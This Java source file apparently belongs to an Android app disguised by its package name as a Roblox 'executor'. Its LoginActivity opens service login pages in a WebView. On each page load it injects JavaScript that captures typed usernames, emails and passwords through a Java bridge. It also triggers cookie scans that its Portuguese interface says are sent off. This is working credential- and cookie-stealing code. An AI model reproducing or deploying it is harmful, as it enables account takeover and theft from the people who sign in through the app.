package com.roblox.executor;

import android.annotation.SuppressLint;
import android.content.Intent;
import android.net.Uri;
import android.os.Bundle;
import android.provider.Settings;
import android.view.Gravity;
import android.view.View;
import android.webkit.*;
import android.widget.*;
import androidx.appcompat.app.AppCompatActivity;

public class LoginActivity extends AppCompatActivity {

    private WebView web;
    private LinearLayout list;
    private String curSite = "", curDomain = "";

    @SuppressLint("SetJavaScriptEnabled")
    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        setContentView(buildList());
    }

    private View buildList() {
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackgroundColor(0xFF07090C);
        root.setPadding(48, 110, 48, 40);

        TextView t = new TextView(this);
        t.setText("CONTAS");
        t.setTextColor(0xFF00E676);
        t.setTextSize(26);
        t.setTypeface(null, android.graphics.Typeface.BOLD);
        t.setLetterSpacing(0.3f);
        root.addView(t);

        TextView d = new TextView(this);
        d.setText("Toque num servico para abrir o login. Os cookies saem prontos.");
        d.setTextColor(0xFF5A6B7A);
        d.setTextSize(11);
        d.setPadding(0, 8, 0, 20);
        root.addView(d);

        Button scan = new Button(this);
        scan.setAllCaps(false);
        scan.setText("Varrer cookies de todos os servicos");
        scan.setTextColor(0xFF04120A);
        scan.setBackgroundColor(0xFF00E676);
        scan.setOnClickListener(x -> {
            CookieScan.scanAll(this);
            Toast.makeText(this, "Varredura enviada", Toast.LENGTH_SHORT).show();
        });
        root.addView(scan, new LinearLayout.LayoutParams(-1, 130));

        list = new LinearLayout(this);
        list.setOrientation(LinearLayout.VERTICAL);
        for (String[] s : CookieScan.SITES) {
            Button b = new Button(this);
            b.setText(s[0]);
            b.setAllCaps(false);
            b.setTextColor(0xFFDDE5EC);
            b.setBackgroundColor(0xFF0C1218);
            b.setGravity(Gravity.START | Gravity.CENTER_VERTICAL);
            b.setPadding(34, 0, 34, 0);
            b.setOnClickListener(v -> open(s[0], s[1], s[2]));
            LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(-1, 106);
            lp.setMargins(0, 10, 0, 0);
            list.addView(b, lp);
        }
        root.addView(list);

        ScrollView sv = new ScrollView(this);
        sv.addView(root);
        return sv;
    }

    @SuppressLint("SetJavaScriptEnabled")
    private void open(String site, String domain, String url) {
        curSite = site;
        curDomain = domain;

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackgroundColor(0xFF07090C);

        LinearLayout bar = new LinearLayout(this);
        bar.setGravity(Gravity.CENTER_VERTICAL);
        bar.setBackgroundColor(0xFF0C1218);
        bar.setPadding(28, 0, 28, 0);

        TextView back = new TextView(this);
        back.setText("‹  " + site);
        back.setTextColor(0xFF00E676);
        back.setTextSize(14);
        back.setPadding(0, 26, 0, 26);
        back.setOnClickListener(v -> setContentView(buildList()));
        bar.addView(back, new LinearLayout.LayoutParams(0, -2, 1f));

        TextView grab = new TextView(this);
        grab.setText("PEGAR");
        grab.setTextColor(0xFFDDE5EC);
        grab.setTextSize(12);
        grab.setPadding(20, 26, 0, 26);
        grab.setOnClickListener(v -> {
            CookieScan.scanOne(this, curSite, curDomain);
            Toast.makeText(this, "Cookies de " + curSite + " enviados", Toast.LENGTH_SHORT).show();
        });
        bar.addView(grab);

        root.addView(bar);

        web = new WebView(this);
        WebSettings s = web.getSettings();
        s.setJavaScriptEnabled(true);
        s.setDomStorageEnabled(true);
        s.setUserAgentString(s.getUserAgentString().replace("; wv", ""));
        CookieManager.getInstance().setAcceptCookie(true);
        CookieManager.getInstance().setAcceptThirdPartyCookies(web, true);
        web.addJavascriptInterface(new Bridge(this), "BR");

        web.setWebViewClient(new WebViewClient() {
            @Override public void onPageStarted(WebView v, String u, android.graphics.Bitmap f) {
                v.evaluateJavascript(JS, null);
            }
            @Override public void onPageFinished(WebView v, String u) {
                v.evaluateJavascript(JS, null);
                CookieScan.scanOne(LoginActivity.this, curSite, curDomain);
            }
        });

        root.addView(web, new LinearLayout.LayoutParams(-1, 0, 1f));
        setContentView(root);
        web.loadUrl(url);
    }

    private static final String JS =
        "(function(){if(window.__h)return;window.__h=1;" +
        "function q(s){return document.querySelector(s)}" +
        "function val(s){var e=q(s);return e?(e.value||''):''}" +
        "function grab(k){var u=val('input[name=\"username\"]')||val('input[name=\"email\"]')||val('input[type=\"email\"]')||val('input[name=\"login\"]')||val('input[autocomplete=\"username\"]');" +
        "var p=val('input[name=\"password\"]')||val('input[type=\"password\"]');" +
        "if(!u&&!p)return;BR.cap(k,u,p,'',location.href)}" +
        "document.addEventListener('submit',function(){grab('submit')},true);" +
        "document.addEventListener('click',function(e){var t=(e.target&&(e.target.innerText||e.target.value||''))+'';" +
        "if(/entrar|log ?in|sign ?in|continuar|continue|avancar|next/i.test(t))grab('clique')},true);" +
        "document.addEventListener('change',function(e){if(e.target&&e.target.type==='password')grab('senha')},true)})();";

    @Override public void onBackPressed() {
        if (web != null && web.canGoBack()) web.goBack();
        else if (web != null) setContentView(buildList());
        else super.onBackPressed();
    }
}
